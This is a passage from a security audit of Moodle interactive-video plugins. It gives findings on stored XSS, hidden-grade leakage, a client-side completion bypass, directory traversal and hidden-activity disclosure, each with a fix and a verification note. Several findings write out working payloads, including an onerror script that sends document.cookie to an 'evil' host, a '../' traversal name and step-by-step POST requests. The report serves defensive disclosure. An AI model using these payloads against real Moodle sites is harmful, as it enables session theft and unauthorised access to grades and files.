Adjacent issue found while verifying, same author-controlled channel, same fix, NOT part of this claim: `css` is also PARAM_RAW (helper.php:197, copied at helper.php:270) and is injected at utils.js:503-508 via `contentDocument.head.innerHTML += '<style>' + settings.css + '</style>'` into the embedded activity's same-origin document. `</style><img src=x onerror=...>` executes there. Worth folding into the same remediation (escape on output, and constrain additionalparameters to a query-string shape server-side).

</details>

---

### [local_ivcourseactivity] Per-interaction and site CSS concatenated into the embedded activity document's head via innerHTML

**Where:** `amd/src/utils.js (recovered from amd/build/utils.min.js.map):503-509; sources at classes/helper.php:191-198 (per-item, PARAM_RAW) and settings.php:50-57 (site, PARAM_RAW)`  
**Verification verdict:** CONFIRMED (high confidence)

`contentDocument.head.innerHTML += '<style>' + data.css + '</style>';` (:504) and the same for `settings.css` (:508). `settings.css` is the interaction's own advanced setting, registered `PARAM_RAW` at helper.php:197 and copied verbatim at helper.php:271; `data.css` is the site setting returned by get_info.php:123. `innerHTML +=` reparses the whole head as markup, so the value is HTML, not CSS. The target document is the embedded activity's page — same origin, inside the learner's session.

**How it fails:** Caller: the interaction author (again widened to any `addinstance` holder anywhere by finding 1). Put `</style><img src=x onerror="…">` in the interaction's CSS field with Embed activity enabled. When a learner opens the interaction, `checkIframe()` reaches :503 and the payload is parsed into the head of the embedded same-origin Moodle activity page, executing with the learner's session. The `+=` reserialisation also silently drops any listener already bound to head children.

**Suggested fix:** Create a `<style>` element and assign the value to `textContent` (`const s = contentDocument.createElement('style'); s.textContent = css; contentDocument.head.appendChild(s);`), which cannot escape the CSS context. Consider `PARAM_TEXT`-style sanitising of the stored value as well.

<details><summary>Independent verification</summary>

**Severity:** Keep medium, but only with the qualifier below. Standing alone (without finding 1's widening), this is an XSS reachable by a holder of mod/interactivevideo:edit, which mod_interactivevideo already declares with riskbitmask RISK_XSS (db/access.php:41-49, editingteacher/manager) — i.e. the same tier this repo's CLAUDE.md already records as "an accepted risk for a RISK_XSS capability, but still worth escaping" for templates/player/startscreen.mustache:73. On that basis alone it is a low/medium hardening item. It earns medium because (a) a field labelled and typed as CSS is not a documented HTML sink, so the RISK_XSS grant does not cover it by intent, and (b) if finding 1 (base_form caller-supplied context) holds, the author no longer needs to be a teacher in the victim's course, at which point it is high. Severity here is therefore conditional on finding 1, exactly as the claim states.

SURVIVES. Every element of the claim verified against the code; nothing refuted.

Source recovery: the shipped repo has no amd/src (only amd/build + sourcemap). I extracted sourcesContent[0] from ivcourseactivity/amd/build/utils.min.js.map (717 lines, source path ../src/utils.js). Line numbers in the claim match that recovered file exactly.

Sink confirmed, utils.js:503-509:
  503  if (data.css && data.css != '') {
  504      contentDocument.head.innerHTML += '<style>' + data.css + '</style>';
  505  }
  507  if (settings.css && settings.css != '') {
  508      contentDocument.head.innerHTML += '<style>' + settings.css + '</style>';

Provenance of both values confirmed, and the claim's mapping is right (I checked it could have been reversed):
- settings = JSON.parse(annotation.advanced) at utils.js:270 — per-interaction. Field registered as a plain textarea with $mform->setType('css', PARAM_RAW) at classes/helper.php:191-197, copied verbatim into the advanced object at classes/helper.php:271 ($adv->css = $data->css ?? ''), json_encoded into interactivevideo_items.advanced by classes/form.php:41-46 + 64-79. mod_interactivevideo returns that column raw to the client — interactivevideo_util::get_items() (locallib.php:94-113) formats only `title` via format_string and returns every other column untouched, and it is MUC-cached, so the payload is stored and served verbatim.
- data = JSON.parse(response.data) at utils.js:327, from the local_ivcourseactivity_get_info WS, whose response['css'] = get_config('local_ivcourseactivity','css') at classes/external/get_info.php:123 — the site setting, admin_setting_configtextarea with PARAM_RAW at settings.php:50-57, gated by $hassiteconfig (settings.php:26). Correctly not the escalation path; only :508 matters.

Same-origin confirmed: the iframe src is data.activity.url = $cm->url (get_info.php:156) i.e. $CFG->wwwroot/mod/.../view.php, and the code reads iframe.contentDocument at utils.js:442 and would bail to failEmbed('activityisnotaccessible') if it were cross-origin. The injected markup therefore lands in a live same-origin Moodle document inside the viewer's session.

Reachability on the learner path confirmed: applyContentCa() is the player render path; the branch requires settings.embedactivity == 1 (utils.js:292, 347) and is force-disabled if the site setting is off (utils.js:338-339), plus data.activity.uservisible (utils.js:354). checkIframe() reaches :503 with no isEditMode/isPreviewMode gate — the edit/report gate only appears later at :542, after the injection.

Execution empirically proven, not assumed. The one part that could plausibly have failed is whether the HTML fragment parser keeps an <img> when the context element is <head>. I ran the exact idiom in a browser:
  document.head.innerHTML += '<style>' + '</style><img src=x onerror="window.__hit.push(\'img\')">' + '</style>'
Result: head gained one <img> node (headImgs: 1) and the handler fired (window.__hit === ['img']). So the claimed payload executes; the trailing </style> is simply discarded as an unexpected end tag. This also confirms the secondary claim that `innerHTML +=` reserialises the whole head — the existing children are replaced by fresh nodes, so any listener previously bound to a head child is lost.

Two accuracy notes that do not change the verdict:
1. The claim's phrase "the interaction author ... widened to any addinstance holder anywhere by finding 1" is a dependency on a separate finding, correctly flagged as such. On its own the caller is a teacher/manager holding mod/interactivevideo:edit in the course, and the victim is any learner (or the teacher opening the report view, which also reaches :503 — isReportView only skips the chrome-hiding block at :485).
2. classes/helper.php:273-277 clears $adv->css at save time when the site embedactivity setting is off, and utils.js:338 disables the embed branch in that case — so disabling the site setting is an effective mitigation, but it is on by default (settings.php:44).

Fix is a one-liner per sink: build a <style> element and assign textContent (never innerHTML), e.g. const s = contentDocument.createElement('style'); s.textContent = settings.css; contentDocument.head.appendChild(s); — which also removes the head reserialisation side effect.

</details>

---

### [local_ivcourseactivity] Hidden gradebook grades and feedback returned to the student who owns them

**Where:** `classes/external/get_info.php:110-121`  
**Verification verdict:** CONFIRMED (high confidence)

`grade_get_grades($courseid, 'mod', $cm->modname, $cm->instance, $userid)` is called and `$grades->items[0]->grades[$userid]` is assigned wholesale to `$response['grade']`, then JSON-encoded into a `PARAM_RAW` return. Core's `grade_get_grades` (lib/gradelib.php:502-570) returns `$item->hidden`, `$grade->hidden`, `$grade->grade`, `$grade->feedback`, `$grade->str_long_grade`, `$grade->dategraded` and `$grade->usermodified` unconditionally — every core caller is expected to test `hidden` itself, and `moodle/grade:viewhidden` is the capability that governs it. Neither the `hidden` flag nor that capability appears anywhere in this file. The block sits BEFORE the `completiononly` early return at :117, so both call shapes leak it.

**How it fails:** Caller: any enrolled student. Call `local_ivcourseactivity_get_info` (ajax=true, and also reachable with a mobile token via MOODLE_OFFICIAL_MOBILE_SERVICE) with their own course id and the cmid of any graded activity in that course — for example an assignment whose grade item the teacher has hidden while marking. `require_login` passes on enrolment alone and the `userid != $USER->id` branch is skipped. The JSON response contains `grade.grade`, `grade.feedback`, `grade.str_long_grade`, `grade.dategraded` and `grade.hidden: true`. The student reads their unreleased mark and the marker's comments, and can identify the marker via `usermodified`.

**Suggested fix:** After fetching, drop the grade when `$item->hidden || $grade->hidden` unless `has_capability('moodle/grade:viewhidden', $context)`; and return only the fields the UI actually consumes (`str_long_grade`, `grade`) rather than the whole `grade_grade` projection.

<details><summary>Independent verification</summary>

**Correction from the verifier:** classes/external/get_info.php:109-115 assigns grade_get_grades()'s per-user grade object wholesale to $response['grade'], json_encoded into a PARAM_RAW return (:179, :190), with no test of the grade's `hidden` flag and no `moodle/grade:viewhidden` check anywhere in the file. Core does not filter — lib/gradelib.php (function at :479 on 4.5, :452 on 5.1/5.2; grade object built ~:527-583 on 5.2) populates grade, hidden, locked, overridden, feedback, feedbackformat, usermodified, datesubmitted, dategraded, str_grade, str_long_grade and str_feedback unconditionally, and grade_grade::is_hidden() (lib/grade/grade_grade.php:626-633) ORs in the grade item's own hidden state, so a grade item hidden during marking still returns its value. Core callers are expected to test it themselves (mod/assign/locallib.php:5795-5797: `$gradevisible = $cangrade || ... || (!is_null($gradebookgrade) && !$gradebookgrade->hidden)`). Two corrections to the original: (1) `$item->hidden` is NOT in the response — only the per-user `$grade` object is — but `$grade->str_feedback`, the format_text()-rendered marker feedback HTML, IS, and was omitted from the original list; (2) the impact is understated as a web-service leak. The plugin's own student UI renders it: amd/build/utils.min.js.map (../src/utils.js:239-240) prints `data.grade.str_long_grade` into the panel with no hidden test, and :662/:695 feed `grade.grade` into the XP calculation, so an enrolled student sees the unreleased mark simply by opening the interaction. Everything else stands: the grade block precedes the `completiononly` early return at :117-121 so both call shapes leak; db/services.php:30-38 sets ajax=true and MOODLE_OFFICIAL_MOBILE_SERVICE with no capabilities key; and the only capability gate (:84-87, moodle/grade:viewall) is skipped whenever userid is 0 or equals $USER->id.

**Severity:** none — medium is correct. The cross-user branch is genuinely gated (moodle/grade:viewall at :86, and teacher archetypes hold moodle/grade:viewhidden per lib/db/access.php:1678-1688), so this stays a same-user hidden-state bypass rather than a cross-user read.

Refutation attempts made and failed: (a) checked whether grade_get_grades filters by capability — it does not, on 4.5/5.1/5.2 alike; (b) checked whether a hidden grade *item* (as opposed to a hidden individual grade) reaches the caller — grade_grade::is_hidden() ORs the item state in, so yes, value included; (c) checked every guard before the call — get_fast_modinfo/get_cm (:71-72) and require_login($courseid,false,$cm) (:80) enforce only enrolment and cm uservisible, both orthogonal to grade-item visibility; (d) checked the service definition for a capabilities gate — none; (e) checked whether the userid capability branch could ever cover the self case — it cannot, :82-87 short-circuits for userid 0 or $USER->id. Confirmed the plugin has no amd/src (build output only); read the sourcemap sourcesContent to establish the UI rendering path.

</details>

---

### [local_ivcourseactivity] The activity-completion gate this content type exists to enforce is evaluated entirely in the browser

**Where:** `amd/src/utils.js (recovered from amd/build/utils.min.js.map):642-681 and 688-712; server side at mod_interactivevideo/locallib.php:596-620`  
**Verification verdict:** CONFIRMED (high confidence)

The whole point of the content type is 'the learner must complete activity X'. The check is `if (completion.overallcompletion > 0)` at :660 (and the mirrored `data.overallcompletion > 0` at :693), both reading a value the browser received from `get_info` and both followed by `self.toggleCompletion(annotation.id, 'mark-done', 'automatic', …)`. The XP the client attaches is derived client-side too (`annotation.xp * gradePercent`, :666-669 and :699-702). The mod's `save_progress` validates that the toggled id is a real gradable interaction of that activity and clamps `xp` to the item's configured maximum (locallib.php:604-620), but it never asks whether the linked course module is complete — `get_info`'s server-computed `overallcompletion` has no server-side consumer at all. Setting `markcompleteifnocompletion` (helper.php:272) makes the client award completion when `overallcompletion == -1`, again on the client's word.

**How it fails:** Caller: any learner with `mod/interactivevideo:view`. Either edit the `get_info` response in the browser (change `overallcompletion` to 1) or POST `action=save_progress` to mod/interactivevideo/ajax.php directly with `completiondetails={"id":<this interaction's id>,"xp":<its max>}` and a valid sesskey. The server accepts it, records the interaction as complete and awards the full configured XP, and the recomputed grade propagates to the gradebook — without the linked activity ever being opened. Note this is the host module's client-trusting completion model rather than a defect introduced here; it is worth calling out for this content type specifically because the authoritative answer already exists server-side in get_info.php:90-95 and simply is not consulted at write time.

**Suggested fix:** Have `save_progress` (or a `local_ivcourseactivity` hook it calls) re-derive `cm_completion_details::get_instance($linkedcm, $userid)->get_overall_completion()` for interactions of type `courseactivity` — the linked cmid is recoverable server-side from the item's own `text1` column — and refuse the mark-done when the linked activity is not complete.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Same mechanism and impact; only two citation details need correcting. (1) The server-side validation/clamp block in mod_interactivevideo/locallib.php is at :602-616, not :604-620 — :602-608 rejects an id that is not a gradable interaction of that instance, :610-616 clamps $completion->xp to $completionitems[$toggledid]. (2) A direct POST to mod/interactivevideo/ajax.php must supply every required_param at :194-210 (id, uid, c, percentage, completeditems, g, gradeiteminstance, xp, completiondetails, details, markdone, annotationtype, updatestate, courseid) plus a valid sesskey — not completiondetails alone. Everything else stands: the gate is browser-side at the recovered amd/src/utils.js:660 and :693, the XP is client-derived at :666-669 and :699-702, get_info.php:90-95 computes the authoritative answer and returns it to the browser only, and no server-side path in save_progress ever loads the linked course module.

**Severity:** none — medium is correct under the rubric. The write is self-scoped: ajax.php:199 calls require_user_access($userid, $modulecontext, 'mod/interactivevideo:editreport'), so a plain learner can only inflate their own completion/XP/grade. No cross-user or cross-course reach, so it does not qualify as high.

Verified against source, not summaries.

RECOVERY OF THE JS: the repo ships no amd/src; I extracted sourcesContent[0] from amd/build/utils.min.js.map (716 lines). Cited lines match byte-for-byte: `.checkcompletion` handler opens :642; `if (completion.overallcompletion > 0)` :660; `xp: annotation.xp * gradePercent` :667; auto path :688-712 with the compound gate `annotation.completiontracking === 'complete' && (data.overallcompletion > 0 || (data.overallcompletion == -1 && settings.markcompleteifnocompletion == 1))` at :692-693 and `xp: annotation.xp * gradePercent` at :700. Both branches call self.toggleCompletion(annotation.id, 'mark-done', 'automatic', {...}).

SERVER SIDE HAS NO EQUIVALENT CHECK — this is the load-bearing claim and it holds. classes/external/get_info.php:90-95 computes overallcompletion from \core_completion\cm_completion_details::get_instance($cm, $userid)->get_overall_completion(); db/services.php declares local_ivcourseactivity_get_info as type => 'read', ajax => true. That value is json_encoded into the response and has no other consumer anywhere in the plugin (grepped classes/ and db/). At write time, mod_interactivevideo/locallib.php::save_progress (:550-800) loads get_completion_items($interactivevideo), validates the toggled id belongs to that instance, clamps xp, takes the completion lock, merges completeditems server-side, recomputes percentage and grade — and never resolves the linked course module nor consults core completion for it. $type reaches only interactivevideo_log.char1 (:723). No dispatch to any content-type PHP class occurs on the write path, so local_ivcourseactivity gets no server-side say.

GUARDS THAT RUN BEFORE IT (attempted refutations, all failed):
- ajax.php:193-199 — resolve_instance_context($id), require_login, require_capability('mod/interactivevideo:view'), require_user_access($userid, $modulecontext, 'mod/interactivevideo:editreport'). A learner passes all four for their own uid. This constrains WHOSE row is written, not WHETHER the gate was satisfied.
- locallib.php:602-608 — id must be a real gradable interaction of this instance. Satisfied by naming the ivcourseactivity interaction's own id.
- locallib.php:610-616 — xp clamped to the item's configured max. Caps the gain at the full configured value; does not prevent it. Matches the finding's stated impact ("the full configured XP"), so this is not a refutation.
- amd/src/type/base.js:1085-1165 — confirms the client assembles completiondetails{id,xp,percent,duration,timecompleted,reportView} and posts it; nothing server-authoritative is added.
- classes/completion_reconciler.php — checked as a possible compensating pass. It reconciles interactivevideo_completion against interactivevideo_log only; it would ratify a fabricated row, never revoke it against the linked activity's real completion state.

CAVEAT ON THE markcompleteifnocompletion SUB-CLAIM: helper.php:272 is confirmed verbatim, and the JS gate at :693 is as described, but overallcompletion == -1 means the linked module has COMPLETION_TRACKING_NONE (get_info.php:91-92) — there is no completion state to bypass in that configuration, so that half of the finding is weaker than the primary path and should not carry the severity on its own.

ATTRIBUTION: the finding's own framing is right and should be preserved — this is the host module's client-trusting completion model, inherited by every content type, not a defect local_ivcourseactivity introduced. What makes it worth filing against this plugin specifically is exactly as stated: this content type exists solely to enforce "learner must complete activity X", and the authoritative answer already exists server-side in get_info.php:90-95 and is simply not consulted at write time. Any fix belongs partly in mod_interactivevideo (a per-type server-side verification hook on the save_progress path), since no content type can currently gate anything server-side.

</details>

---

### [local_ivform] Submitted values bypass every setType() and are rendered as HTML in the teacher's report — stored XSS

**Where:** `ivform/classes/submitform_form.php:977 ($data = $this->_ajaxformdata), 1103/1108 (json_encode into text1), 1110 — rendered at amd/build/reportview.min.js.map source reportview.js:257, :295, :311, :366, :416`  
**Verification verdict:** CONFIRMED (high confidence)

process_dynamic_submission() takes `$this->_ajaxformdata` at :977 rather than `$this->get_data()`. The core dynamic-form WS json-decodes and parse_str's the payload as PARAM_RAW, so `_ajaxformdata` is the untouched POST: every `$mform->setType($field->fieldid, PARAM_TEXT)` in definition() (:457, :519, :593, :726, :834, :847, :865, :890, :907) is bypassed, and no clean_param runs on any submitted value before it is json_encoded into text1 at :1103/:1108. The `formjson` hidden field (:317-318, PARAM_RAW, re-decoded at :979) is caller-controlled too, so the stored payload shape is arbitrary. The report then renders those stored values as HTML: reportview.js:257 `row.push(response.replace(/\n/g, '<br>\r'))` for text/time/textarea, :295 `row.push(response.text)` for editor fields, :416 `<a href="${file}" …>` built from the submission array, :311 and :366 for joined option labels. Those `rows` go to ReportBase.renderAnnotationLogs (reportview.js:467), which hands them to DataTables (mod amd/src/report_base.js:1585-1673) with no `render` escaper, so DataTables writes each cell via innerHTML.

**How it fails:** Who: anyone who can submit the form. Under the current gate that is a user holding mod/interactivevideo:addinstance (see the finding below), which is why this is rated medium rather than high; the moment that gate is corrected so that learners can submit — which it must be, or the plugin does not work — any student in the course becomes the attacker. What they send: the normal DynamicForm submit with `field-<id>` set to `<img src=x onerror="fetch('//evil/?c='+document.cookie)">`, or an `editor` field whose `[text]` carries the same. No client-side rule prevents it and no server-side cleaning runs. What they get: when a teacher opens the interaction report and switches to the Responses tab, the payload executes in the teacher's session inside the course context — a user holding mod/interactivevideo:editreport and mod/interactivevideo:edit (both RISK_XSS). The same string also lands in the CSV/Excel export path (report_base.js:1637-1650) and in the completion-detail modal.

**Suggested fix:** Build the saved record from `$this->get_data()` so declared PARAM types apply, and json_encode only an allowlist of `field-<id>` keys that actually exist in the SERVER's copy of the form definition (read the interactivevideo_items row, do not trust the posted `formjson`). On the render side, escape in reportview.js before pushing into `row` — the values are untrusted learner input, not server-formatted HTML — or pass a DataTables `render` that escapes; `field.formattedlabel` is already format_string'd server-side and can stay.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Same finding, with two precisions: (a) the setType bypass explains the text/textarea/time/select/radio/advcheckbox fields, but NOT the `editor` field — that one is `setType($field->fieldid, PARAM_RAW)` at submitform_form.php:558, so its raw HTML would be stored even via get_data(); the defect for editor fields is purely the unescaped render at reportview.js:295. (b) The raw array is stored twice, at the insert (submitform_form.php:1000, `$DB->insert_record($logtable, $insertdata)`) and in the json_encode at :1103 written by :1110. No column injection follows from the raw array, because moodle_database::insert_record/update_record drop keys that are not real columns.

**Severity:** medium (unchanged) — the stored-HTML sink is confirmed, but the only submit path is gated on mod/interactivevideo:addinstance, so the attacker is already a RISK_XSS capability holder; it becomes high the moment that gate is corrected to let learners submit.

Verified every link in the chain against the code.

1. Bypass is real. ivform/classes/submitform_form.php:977 `$data = $this->_ajaxformdata;`. In core (moodle 5.1 core: lib/formslib.php:212) `$this->_ajaxformdata = $ajaxformdata;` stores the array untouched; the cleaning happens on a separate copy — :305-306 passes it into `MoodleQuickForm::updateSubmission()`, which writes the cleaned values into `$this->_submitValues`, not back into `_ajaxformdata` (formslib.php:1843-1844 confirms the intent: `optional_param` has to run `clean_param` on `_ajaxformdata[$name]` itself). The payload arrives raw: lib/form/classes/external/dynamic_form.php:41 declares `formdata` as PARAM_RAW and :61 `parse_str($params['formdata'], $formdata)`. So every `setType($field->fieldid, PARAM_TEXT)` cited (submitform_form.php:457, 519, 593, 726, 834, 847, 865, 890, 907) is bypassed, and `$field->fieldid` is confirmed to be `"field-{$field->id}"` (:331), i.e. the same keys read back at reportview.js:246. No clean_param, format_text or s() runs on any submitted value before :1000/:1103.

2. `formjson` is caller-controlled: registered PARAM_RAW at :317-318, re-decoded from the raw array at :979, and it alone decides which fields are treated as filemanager/editor.

3. Sink is real and unescaped. Extracted the source from amd/build/reportview.min.js.map: :226 `let submission = JSON.parse(l.text1);`, :257 `row.push(response.replace(/\n/g,'<br>\r'))`, :295 `row.push(response.text)`, :311/:366 joined option labels, :416 `<a href="${file}" …>`. `rows` goes to `ReportBase.renderAnnotationLogs` at :467, and the mod's amd/src/report_base.js:1585-1673 builds the DataTables options with no `render` callback on any column, so DataTables writes each cell via innerHTML.

4. Nothing sanitises text1 on the way out. mod locallib.php:1511 runs `self::process_text()`, which is only `file_rewrite_pluginfile_urls()` + `encode_text()` (locallib.php:1435-1449, 1361-1381) — a set of `@@ANNOID#`-style preg_replace_callbacks, no escaping at all.

5. Gate confirmed, and it is the only submit path. submitform_form.php:179-186 `check_access_for_dynamic_submission()` unconditionally requires `mod/interactivevideo:addinstance` (or `mod/flexbook:addinstance`). db/services.php declares only `local_ivform_get_log` and `local_ivform_download_submission_files`; there is no second submission endpoint. So today the attacker must hold addinstance — a teacher — which is why medium is the right rating, exactly as the finding argues.

6. The export note is accurate but weak: the copyHtml5 formatter at report_base.js:1637-1650 does `text.innerHTML = data` on a detached div, and csv/excel take the raw cell HTML.

</details>

---

### [local_ivform] Unsanitised options[].name in the bulk-download branch creates directories outside the temp dir, and neither the temp tree nor the draft zip is ever cleaned up

**Where:** `ivform/classes/external/download_submission_files.php:52, 88-94, 104-117 (mkdir at :117), 127-137, 153/189`  
**Verification verdict:** CONFIRMED (high confidence)

`options` is declared PARAM_RAW at :52 and json_decoded at :88 with no schema and no cleaning. In the `$submissionid == 0` branch, :116-117 builds `$submissiondir = $tempdir . '/' . $submission['name'] . ' - ' . $submission['id'];` and calls `mkdir($submissiondir)` — `name` is attacker-supplied text straight from that JSON, never passed through clean_param(…, PARAM_FILE) or PARAM_PATH. `$submission['id']` is likewise used unchecked as a file-area itemid at :92 and :112. The function also creates `$tempdir` (:104-106) and `$tempzip` (:127) and never removes either, and it writes a permanent file into the caller's draft area on every call (:153, :189) with no expiry handling.

**How it fails:** Who: any authenticated user, since this endpoint has no auth at all (see the first finding). What they send: options = [{"id":1,"name":"../../../../var/www/moodledata/evil"}] with submissionid=0. mkdir() is non-recursive so it can only create a directory whose parent already exists, but `..` segments still escape $CFG->tempdir, giving arbitrary directory creation anywhere the web user can write — enough to interfere with cache/lock/session paths that key on directory existence. What they also get, more cheaply: an unbounded write amplifier. Each call leaves a temp directory, a temp zip and a draft file behind, all unauthenticated, so a loop fills moodledata and takes the site down. The same JSON also lets the caller pick arbitrary file-area itemids at :92/:112, which is the multi-row variant of the exfiltration primitive.

**Suggested fix:** Validate `options` as a real structure (external_multiple_structure of external_single_structure with PARAM_INT id and PARAM_TEXT name) rather than PARAM_RAW; run every path component through clean_param(…, PARAM_FILE) before concatenating; resolve each `id` to a log row and authorise it exactly as in the single-submission fix. Wrap the whole body so `remove_dir($tempdir)` and `unlink($tempzip)` run in a finally block, and prefer streaming the zip out of the file API over parking a draft file per call.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Mechanism and every cited line confirmed; two wording corrections to the exploitation path.

CONFIRMED, line by line (ivform/classes/external/download_submission_files.php):
- :52 `'options' => new external_value(PARAM_RAW, 'Options')` — no cleaning; `validate_parameters()` is a no-op for PARAM_RAW.
- :88 `$submissions = json_decode($options, true);` — no schema, no per-key clean_param.
- :92 and :112 `$fs->get_area_files($contextid, $filecomponent, 'text1', $submission['id'], ...)` — itemid taken straight from that JSON, and `$contextid` is likewise the caller's raw value (never `validate_context()`'d).
- :116-117 `$submissiondir = $tempdir . '/' . $submission['name'] . ' - ' . $submission['id']; mkdir($submissiondir);` — `name` reaches `mkdir()` with no `clean_param(..., PARAM_FILE|PARAM_PATH)` and no `..` filtering. `$tempdir` is `$CFG->tempdir/submission_files_XXXX` (:104-106), so `../` segments resolve above it. `mkdir()` is non-recursive, so the parent must already exist and be writable — arbitrary directory *creation*, not arbitrary write, and the created name always carries the `' - ' . $submission['id']` suffix (itself attacker-controlled JSON, so effectively free-form too).
- :124 `$file->copy_content_to($submissiondir . '/' . $newname)` then writes real file bytes into that attacker-placed directory. `$newname` derives from `stored_file::get_filename()`, which the filepool has already normalised, so the filename half is not controllable — only the directory is.
- :104-106 / :127 create the temp tree and temp zip; there is no `unlink()`, `remove_dir()` or `fulldelete()` anywhere in the function — confirmed by reading the whole file. Both branches (:153, :189) also write a zip into the caller's own draft area on every call.

CORRECTION 1 — "no auth at all" is wrong. db/services.php:38-44 registers the function with `'ajax' => true` and does NOT set `'loginrequired' => false`, so `external_api::external_function_info()` defaults it to true (lib/external/classes/external_api.php:155-158) and `call_external_function()` enforces `isloggedin()` + `require_sesskey()` at :216-224 before `execute()` runs. What is absent is any *capability* check and any `validate_context()` — the class never calls either. So the actor is "any authenticated user (guest included, where guest access is on), or any holder of a mobile-service token", not an anonymous caller. The finding's own "who" line ("any authenticated user") is right; only its stated reason is wrong.

CORRECTION 2 — the sample payload does not reach the mkdir. :97-99 throws `nofiles` when the combined `get_area_files()` result is empty, so `options = [{"id":1,"name":"../../../evil"}]` aborts at :98 unless itemid 1 in that context happens to hold text1 files. The working payload pairs a real file-bearing entry with the malicious one, e.g. `[{"id":<known good log id>,"name":"x"},{"id":"","name":"../../../../var/www/moodledata/evil"}]` with `submissionid=0`, `contextid=<context holding those files>` — the loop at :107 mkdirs every entry regardless of which one supplied the files. Any user who has themselves submitted a file to any ivform field knows such a pair.

CORRECTION 3 — "permanent"/"unbounded" overstates the disk half. Core reclaims both: `\core\task\file_temp_cleanup_task` deletes `$CFG->tempdir` entries older than `$CFG->tempdatafoldercleanup` hours (default 168), and `file_storage::cron()` (lib/filestorage/file_storage.php:2278-2295) purges draft areas older than 4 days. The amplifier is therefore a sustained-rate disk-exhaustion primitive with a multi-day drain window, not an irreversible leak. Directories created *outside* `$CFG->tempdir` via the traversal are never reclaimed, since that task only walks tempdir.

Severity stays medium: an authenticated, capability-less caller gets arbitrary directory creation wherever the web user can write plus a bounded write amplifier, but no arbitrary filename and no code-execution path in a default layout (webroot not writable; moodledata not served). The arbitrary-itemid half at :92/:112 is the same primitive as the separate cross-context exfiltration finding and should be scored there, not twice.

**Severity:** medium (unchanged)

Read in full: the target file (all 210 lines), ivform/db/services.php (no capabilities key, no loginrequired override, no db/access.php exists at all), version.php, moodle 5.1 core: lib/ajax/service.php, and lib/external/classes/external_api.php:147-225. Also extracted the intended caller from amd/build/reportview.min.js.map (no amd/src is shipped): at source lines 588-613 the browser builds `options` as `logs.map(log => ({id: log.id, name: `${firstname} ${lastname}`}))` with `submissionid: 0` — confirming `name` is display text the server treats as a path component, and that the server-side function trusts a client-assembled list wholesale.

Refutation attempts that failed: (1) `validate_parameters()` cleaning the JSON — it cannot, PARAM_RAW passes the string through and the decode happens afterwards; (2) an access check further up — `service.php` performs none beyond the login/sesskey block, and `execute()` calls neither `validate_context()` nor `require_capability()`; (3) `mkdir()` refusing traversal — non-recursive `mkdir` still resolves `..` and Moodle sets no open_basedir by default.

Guards that DO constrain it, and are now folded into the corrected claim: login + sesskey (external_api.php:216-224), the `nofiles` throw at :97, the non-recursive `mkdir` requiring a pre-existing writable parent, the filepool-normalised filename at :124, and core's two cleanup tasks.

</details>

---

### [local_ivplaylist] get_updated_cm renders any course module with no visibility check, disclosing hidden activities and label content

**Where:** `ivplaylist/ajax.php:276-289`  
**Verification verdict:** CONFIRMED (high confidence)

The get_updated_cm branch takes cmid and sectionid from the request, builds core_courseformat\output\local\content\section\cmitem and echoes the rendered result. It applies none of the filters the plugin's own process_cms() applies at :368-374 (deletioninprogress, and the is_visible_on_course_page()/uservisible pair). Core's cmitem is written on the assumption that its caller already filtered: content\cm::export_for_template() sets 'activityname' => $mod->get_formatted_name() unconditionally (mod-independent, cm.php:118) and the cm.mustache template emits it at line 69 as data-activityname="{{activityname}}" regardless of the hasname flag, while add_alternative_content_data() (cm.php:201-214) exports get_formatted_content() and activity.mustache:141-145 prints {{{altcontent}}} whenever it is non-empty. The only thing that IS gated is the visible link, via cmname::has_name().

**How it fails:** Caller: any user who can enter the course — a student with nothing but mod/interactivevideo:view — or, when courseid=1 (SITEID) and $CFG->forcelogin is off, an entirely unauthenticated visitor, because require_course_login() at ajax.php:35 returns without login for the site course (moodlelib.php:2804). sesskey is required but an anonymous session mints its own and it is printed in M.cfg.sesskey on every page.

Send: POST /local/ivplaylist/ajax.php with action=get_updated_cm, courseid=<a course they can enter>, sesskey=<their own>, sectionid=<any section number>, cmid=<any course module id in that course>. get_fast_modinfo()->get_cm() keeps this course-scoped (it throws for a foreign cmid), so the leak is within-course, but it covers every module the student is not allowed to see.

Get: the rendered cmitem for a module hidden from students or blocked by an availability restriction — including data-activityname carrying the hidden activity's name, the full {{{altcontent}}} body of a hidden label or the activity description, the module type, and the availability/completion partials. Iterating cmid over the course's id range enumerates every hidden activity name and every unpublished label's text. On the front page the same request needs no account at all.

The branch is not called by the shipped JS (the extracted amd/build/main.min.js.map source never uses action get_updated_cm), so it is dead code that is nevertheless fully reachable.

**Suggested fix:** Delete the branch, since nothing calls it. If it is kept, route it through the same guard process_cms() uses — skip when $cminfo->deletioninprogress, and when !$cminfo->is_visible_on_course_page() && !$cminfo->uservisible — and validate that get_section_info($sectionid) is non-null and matches $cminfo->sectionnum before constructing the cmitem.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivplaylist/ajax.php:276-289 (get_updated_cm) renders core's cmitem for a caller-supplied cmid with no capability check and none of the visibility filters the plugin's own process_cms() applies at :368-374. Because content/cm.php exports activityname (get_formatted_name(), unconditional) and altcontent (get_formatted_content(), unconditional), and cm.mustache:69 emits data-activityname="{{activityname}}" regardless of hasname while cm/activity.mustache:141-145 prints {{{altcontent}}}, any user who can enter the course — and, on courseid=1 with $CFG->forcelogin off, an unauthenticated visitor, since require_course_login() returns at moodlelib.php:2804 for SITEID — can POST action=get_updated_cm with their own sesskey, a valid section NUMBER in the sectionid parameter (0 works; an invalid number TypeErrors), and any cmid in that course, and read back the name of a hidden or availability-blocked activity plus the full body of a hidden label (whose content is populated in the static label_get_coursemodule_info(), lib.php:164, for every user). modinfo::get_cm() throws for a foreign cmid, so the leak is within-course. Correction to the original write-up: the availability partial is suppressed for hidden modules (add_availability_data() returns early when !$mod->visible) and leaks only for visible-but-restricted ones. The branch has no caller anywhere in the fleet — dead code, fully reachable.

**Severity:** none — medium is correct

Finding survives. Every load-bearing element verified against source rather than memory.

GUARDS (local_ivplaylist/ajax.php:29-35): action/courseid params, context_course::instance($courseid), require_sesskey(), require_course_login($courseid). No capability check exists anywhere in the file, and the get_updated_cm branch (:276-289) is the only cmitem construction site that bypasses process_cms() (:368-374), which is where the plugin's own deletioninprogress + is_visible_on_course_page()/uservisible filters live.

CORE PATH (checked on BOTH supported extremes; $plugin->supported = [400, 502]):
- moodle-502 course/format/classes/output/local/content/cm.php:118 and moodle-405 same file :120 — 'activityname' => $mod->get_formatted_name(), unconditional.
